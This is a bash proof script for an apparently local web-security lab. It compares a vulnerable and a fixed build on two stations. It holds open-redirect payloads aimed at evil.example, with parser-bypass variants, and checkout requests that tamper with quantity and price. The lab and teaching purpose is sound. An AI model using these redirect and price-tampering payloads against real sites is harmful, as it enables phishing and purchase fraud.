#!/usr/bin/env bash
# proof-s1-s2.sh — the first two stations, control then attack, both builds.
# It starts its own server on port 3200 with a throwaway database, so it never
# touches the data you are using in the browser.
set -u

PORT=3200
BASE="http://localhost:$PORT"
DIR="$(cd "$(dirname "$0")/.." && pwd)"
JAR="$(mktemp)"
DATA="$(mktemp -d)"

cleanup() { [ -n "${PID:-}" ] && kill "$PID" 2>/dev/null; rm -rf "$DATA" "$JAR"; }
trap cleanup EXIT

cd "$DIR"
PORT=$PORT DATA_DIR="$DATA" node server.js >/dev/null 2>&1 &
PID=$!

for _ in $(seq 1 100); do
  curl -sf "$BASE/api/health" >/dev/null 2>&1 && break
  sleep 0.1
done

say() { printf '\n=== %s\n' "$*"; }
# Print the status line, the Location header and the body, which is all a
# redirect proof needs.
show() { curl -s -o /tmp/proof-body.$$ -D /tmp/proof-head.$$ "$@"; head -1 /tmp/proof-head.$$; grep -i '^location:' /tmp/proof-head.$$ || true; head -c 400 /tmp/proof-body.$$; echo; }

say "s1 control (vulnerable): next=/orders must stay on this site"
show "$BASE/go?next=/orders" -H 'x-lab-build: vuln'

say "s1 control (fixed): the same, and it must still work"
show "$BASE/go?next=/orders" -H 'x-lab-build: fixed'

say "s1 attack (vulnerable): next=https://evil.example/phish"
show "$BASE/go?next=https://evil.example/phish" -H 'x-lab-build: vuln'

say "s1 attack (fixed): the same request"
show "$BASE/go?next=https://evil.example/phish" -H 'x-lab-build: fixed'

for trick in '//evil.example' '/\evil.example' '%2F%2Fevil.example'; do
  say "s1 parser variant (vulnerable): next=$trick"
  show "$BASE/go?next=$trick" -H 'x-lab-build: vuln'
  say "s1 parser variant (fixed): next=$trick"
  show "$BASE/go?next=$trick" -H 'x-lab-build: fixed'
done

say "s2 sign in as bob (no MFA, so one request)"
curl -s -o /dev/null -w 'login: %{http_code}\n' -c "$JAR" -X POST "$BASE/login" \
  -H 'content-type: application/json' \
  -d '{"email":"bob@globex.test","password":"bob123"}'

say "s2 control (vulnerable): quantity 2 of the 12000 cent lamp"
show -b "$JAR" -X POST "$BASE/checkout" -H 'content-type: application/json' \
  -H 'x-lab-build: vuln' -d '{"product_id":1,"quantity":2,"price_cents":12000}'

say "s2 control (fixed): the same order"
show -b "$JAR" -X POST "$BASE/checkout" -H 'content-type: application/json' \
  -H 'x-lab-build: fixed' -d '{"product_id":1,"quantity":2,"price_cents":12000}'

say "s2 attack A (vulnerable): quantity 500, past the browser's cap of 5"
show -b "$JAR" -X POST "$BASE/checkout" -H 'content-type: application/json' \
  -H 'x-lab-build: vuln' -d '{"product_id":1,"quantity":500,"price_cents":12000}'

say "s2 attack A (fixed): the same request"
show -b "$JAR" -X POST "$BASE/checkout" -H 'content-type: application/json' \
  -H 'x-lab-build: fixed' -d '{"product_id":1,"quantity":500,"price_cents":12000}'

say "s2 attack B (vulnerable): price_cents 100 for a 12000 cent product"
show -b "$JAR" -X POST "$BASE/checkout" -H 'content-type: application/json' \
  -H 'x-lab-build: vuln' -d '{"product_id":1,"quantity":1,"price_cents":100}'

say "s2 attack B (fixed): the same request"
show -b "$JAR" -X POST "$BASE/checkout" -H 'content-type: application/json' \
  -H 'x-lab-build: fixed' -d '{"product_id":1,"quantity":1,"price_cents":100}'
